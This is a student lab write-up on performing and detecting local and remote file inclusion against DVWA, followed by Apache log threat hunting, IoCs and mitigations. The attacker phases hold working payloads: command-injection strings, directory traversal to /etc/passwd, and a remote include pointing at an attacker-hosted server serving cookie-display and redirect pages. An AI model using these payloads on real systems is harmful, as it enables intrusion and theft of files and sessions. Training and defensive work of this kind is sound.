# 🛡️ Assisted Lab: Performing and Detecting LFI/RFI (DVWA)

## 📌 Overview
This lab demonstrates how **File Inclusion** features in web applications can be abused when user-controlled input is unsafely passed into include/require functions. I executed both:

- **LFI (Local File Inclusion):** forcing the app to include local server files (e.g., hidden application files, `/etc/passwd`)
- **RFI (Remote File Inclusion):** forcing the app to include content hosted on an attacker-controlled web server (Kali), enabling remote script delivery and chaining into XSS-style outcomes

After exploitation, I switched to a defender role and performed **threat hunting** in Apache logs to identify **IoCs** and reconstruct attacker activity.

---

## 🎯 Objectives (CompTIA CySA+ Alignment)
- **1.1** Explain the importance of system and network architecture concepts in security operations  
- **1.2** Analyze indicators of potentially malicious activity  
- **1.3** Use appropriate tools/techniques to determine malicious activity  
- **1.4** Compare and contrast threat-intelligence and threat-hunting concepts  
- **2.4** Recommend controls to mitigate attacks and software vulnerabilities  
- **3.2** Perform incident response activities  
- **3.5** Explain concepts related to attack methodology frameworks  

---

## 🖥️ Environment

| Component | Details |
|---|---|
| Attacker VM | **KALI** (Kali Linux) |
| Target VM | **LAMP** (Ubuntu Server + Apache2) |
| Target App | **DVWA** |
| Target URL | `http://dvwa.structureality.com` |
| Investigation Logs | `/var/log/apache2/access.log` |
| Attacker Web Server | `python -m http.server 9999` |
| Attacker Socket | `10.1.16.66:9999` |

---

## 🔹 Phase 1 — LFI Recon & Exploitation (Attacker View)

### Identify File Inclusion Behavior
On DVWA **File Inclusion**, the URL revealed an include parameter:
- `...?page=file1.php`
- `...?page=file2.php`

I manually tested predictable filenames and confirmed hidden content could be loaded:
- changed URL to `...?page=file3.php`
- changed URL to `...?page=file4.php` (hidden/unlinked)

### Chain: Command Injection → Directory Discovery → LFI Targeting
To find local files to include, I used DVWA Command Injection to enumerate server paths:
- list parent folders:
  - `| ls -l ../../`
- recursive listing to find useful targets:
  - `| ls -lR ../../hackable`

✅ **Lab Question:** *What does the "R" parameter do in the ls command?*  
**Answer:** **Performs recursive display**

Discovered:
- `../../hackable/flags/fi.php`

Included it via LFI:
- `...?page=../../hackable/flags/fi.php`

### Extract Hidden Content (Server-side vs Client-side Rendering)
Viewing `fi.php` in-browser hid or altered content due to server-side execution and browser rendering. To obtain raw source, I copied it into a `.txt` file in a writable directory (uploads), then downloaded it as text.

Steps:
- Copy file into uploads as text:
  - `| cp ../../hackable/flags/fi.php ../../hackable/uploads/fi.txt`
- Download on Kali:
  - `wget http://dvwa.structureality.com/hackable/uploads/fi.txt`
- View raw:
  - `cat fi.txt`

✅ **Lab Question:** *What are the explanations for why some parts of the fi.php file were not visible before extracting the fi.txt copy?*  
**Answer:** **PHP is executed on the server, not shown to the browser from .php files.**

✅ **Lab Question:** *What two files are in the …/hackable/uploads directory? (Select two)*  
**Answer:** **dvwa_email.png** and **fi.txt**

✅ **Lab Question:** *What is the hidden quote revealed in the fi.php content?*  
**Answer:** **My name is Sherlock Holmes. It is my business to know what other people don't know.**

### Exfiltrate System File via LFI + Directory Traversal
Retrieved `/etc/passwd` using traversal to reach the filesystem root:
- `...?page=../../../../../../etc/passwd`

✅ **Lab Question:** *What is the point of "../../../../../../" ?*  
**Answer:** **Use directory traversal to reach the root directory**

---

## 🔹 Phase 2 — RFI Exploitation (Attacker View)

### Host Remote Content on Kali
Started attacker-controlled HTTP server:
```bash
echo 'This is a test' > index.html
python -m http.server 9999
Confirm RFI
Loaded remote content through DVWA include parameter:

...?page=http://10.1.16.66:9999/

Then served additional attacker-controlled payload pages:

index2.html → JS alert

index3.html → cookie display

(optional) index4.html → chained redirect/collection pattern similar to reflected XSS

This demonstrated that RFI can be used to deliver content/scripts from an external host, enabling multi-stage exploitation.

🔹 Phase 3 — Investigation (Threat Hunting in Apache access.log)
Investigation Setup (LAMP)
bash
Copy code
sudo su
cd /var/log/apache2
ls -l
less access.log
Identify Legitimate Included Pages
✅ Lab Question: There should be three files pulled as inclusion pages in access.log which were coded into the website with direct hyperlinks. What are those page names? (Select three)
Answer: file1.php, file2.php, file3.php

Detect Hidden File Enumeration
Observed:

...?page=file4.php
This indicates naming-convention prediction (attacker guessed an unlinked file).

Identify Command Injection Precursor Activity
Repeated hits to:

/vulnerabilities/exec/
followed by LFI path targeting:

...?page=../../hackable/flags/fi.php

✅ Lab Question: Based on the LFI request to ../../hackable/flags/fi.php, what was likely taking place with prior references to /vulnerabilities/exec/?
Answer: Directory and folder discovery

Determine User-Agent for wget Retrieval
When fi.txt was pulled, one request reflected CLI downloading activity.

✅ Lab Question: What is the user agent for the record pulling fi.txt as downloaded text?
Answer: Wget/1.21.3

Confirm Sensitive File Access via LFI
Located:

...?page=../../../../../../etc/passwd
Clear evidence of malicious file inclusion/exfiltration.

Identify Clearest Evidence of RFI
✅ Lab Question: Which is the clearest evidence of an RFI exploit?
Answer: ...?page=http://10.1.16.66:9999/

This indicates the web server was instructed to include external content from an attacker-controlled host.

🔍 Indicators of Compromise
LFI IoCs
Unusual page= values referencing:

../../ traversal patterns

hidden internal pages (e.g., file4.php)

system files (/etc/passwd)

Evidence of discovery chaining:

frequent /vulnerabilities/exec/ requests preceding LFI targets

RFI IoCs
page=http://10.1.16.66:9999/...

repeated remote includes:

index2.html, index3.html, (optional) index4.html

possible chained XSS-style redirect patterns (if index4 was used)

🛡️ Recommendations & Mitigations (2.4)
Prevent LFI/RFI
Never allow arbitrary user input to control file includes

Use strict allowlists (map known values to safe server-side files)

Canonicalize paths and block traversal sequences (../, encoded variants)

Disable remote includes at the platform level (e.g., PHP settings such as allow_url_include=Off)

Run web services with least privilege to reduce file read impact

Detection & Monitoring
Alert on:

../ traversal patterns or deep traversal chains

inclusion of /etc/passwd, /proc/*, .conf, .env and other sensitive paths

page=http:// or page=https:// in parameters (RFI indicator)

unusual user agents (e.g., Wget/*, curl/*) hitting web app endpoints

Centralize Apache logs into SIEM and correlate with web/app telemetry
